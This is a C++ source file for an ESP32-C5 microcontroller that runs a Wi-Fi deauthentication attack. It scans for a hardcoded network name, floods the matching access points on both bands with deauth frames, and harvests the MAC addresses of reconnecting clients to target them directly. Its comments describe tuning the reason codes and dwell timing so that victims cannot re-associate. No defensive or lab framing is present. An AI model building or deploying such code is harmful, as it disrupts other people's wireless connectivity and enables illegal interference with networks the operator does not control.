#include "src/base_mod.h"
#include "src/deauth_mod/deauth.h"
#include <esp_system.h>
#include <cstring>

#define BUTTON_B_GPIO 28  // XIAO ESP32-C5 'B' (Boot) button, active-low

static const char* TARGET_SSID = "Airtel_hars_3341";
enum Phase { PHASE_SCAN, PHASE_BURST };
static Phase g_phase = PHASE_SCAN;

static uint32_t last_scan_ms = 0;
static uint32_t last_status_ms = 0;
static uint32_t burst_rounds = 0;

static uint8_t targetBSSIDs[deauth_mod::MAX_APS][6] = {0};
static size_t targetIndex = 0;
static uint8_t clientMacs[deauth_mod::MAX_CLIENTS][6] = {0};
static size_t clientCount = 0;

void check_button_reset() {
  if (digitalRead(BUTTON_B_GPIO) == LOW) {
    delay(50);
    if (digitalRead(BUTTON_B_GPIO) == LOW) {
      Serial.println("[BTN] B button pressed -> resetting...");
      delay(100);
      esp_restart();
    }
  }
}

// Pull every MAC the harvest mailbox caught during the last rounds.
// No dedicated sniff windows: discovery runs concurrently with the hammer.
static void drain_harvested_clients() {
  uint8_t mac[6];
  while (deauth_mod::harvest_pop(mac)) {
    bool dup = false;
    for (size_t j = 0; j < clientCount; j++) {
      if (memcmp(clientMacs[j], mac, 6) == 0) { dup = true; break; }
    }
    if (!dup && clientCount < deauth_mod::MAX_CLIENTS) {
      memcpy(clientMacs[clientCount], mac, 6);
      clientCount++;
      Serial.printf("[!] Client locked: %02X:%02X:%02X:%02X:%02X:%02X (round %lu)\n",
          mac[0], mac[1], mac[2], mac[3], mac[4], mac[5],
          (unsigned long)burst_rounds);
    }
  }
}

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("[OK] ESP32-C5 serial ready");
  pinMode(BUTTON_B_GPIO, INPUT_PULLUP);
  esp_err_t err = deauth_mod::wifi_scan_init();
  if (err != ESP_OK) {
    Serial.printf("[FAILED] Wifi init\n\t\\__ err: %s\n", esp_err_to_name(err));
    return;
  }
  memset(targetBSSIDs, 0, sizeof(targetBSSIDs));
  targetIndex = 0;
}

void loop() {
  check_button_reset();
  uint32_t now = millis();

  switch (g_phase) {
    case PHASE_SCAN: {
      if (now - last_scan_ms >= 5000) {
        last_scan_ms = now;
        esp_err_t err = deauth_mod::scan_networks();
        if (err != ESP_OK) {
          Serial.printf("[FAILED] scan err: %s\n", esp_err_to_name(err));
          break;
        }
        deauth_mod::serial_print_scan();
        for (int i = 0; i < deauth_mod::ap_count(); i++) {
          if (strcmp(deauth_mod::AP(i)->ssid, TARGET_SSID) == 0) {
            memcpy(
                targetBSSIDs[targetIndex],
                deauth_mod::AP(i)->bssid,
                sizeof(targetBSSIDs[targetIndex])
                );
            targetIndex++;
          }
        }
        if (targetIndex > 0) {
          Serial.printf("[!] Targets found: %d\n", (int)targetIndex);
          Serial.println("[!] Broadcast hammer + background harvest engaged");
          deauth_mod::harvest_start(TARGET_SSID,
              (const uint8_t *)targetBSSIDs, targetIndex);
          g_phase = PHASE_BURST;
        }
      }
      break;
    }

    case PHASE_BURST: {
      // Victim identification runs concurrently with the deauth hammer:
      // kicked clients probe/auth/assoc, and the rx callback catches those
      // during our normal band dwells. Drain and promote to unicast targeting.
      drain_harvested_clients();

      // Alternate reason codes: 1 (unspecified) / 2 (previous auth no
      // longer valid) -- some stacks apply different reconnect backoff.
      uint16_t reason = (burst_rounds & 1) ? 1 : 2;
      // Dwell per visit: ~20 reps (~25ms) so the radio settles and actually
      // transmits on the right band, then hop. The other band's clean
      // window stays far below the ~100-200ms a re-association needs.
      for (size_t i = 0; i < targetIndex; i++) {
        esp_err_t err = deauth_mod::send_deauth_hop(
            targetBSSIDs[i],
            clientCount ? (const uint8_t *)clientMacs : nullptr,
            clientCount,
            reason,
            20);
        if (err != ESP_OK) {
          Serial.printf("[!] hop err: %s\n", esp_err_to_name(err));
        }
      }
      burst_rounds++;
      if (now - last_status_ms >= 2000) {
        last_status_ms = now;
        uint32_t ok, fail;
        deauth_mod::hop_stats(ok, fail);
        Serial.printf("[~] round %lu | bands %d | clients %d | tx ok %lu fail %lu\n",
            (unsigned long)burst_rounds, (int)targetIndex, (int)clientCount,
            (unsigned long)ok, (unsigned long)fail);
      }
      break;
    }
  }
}
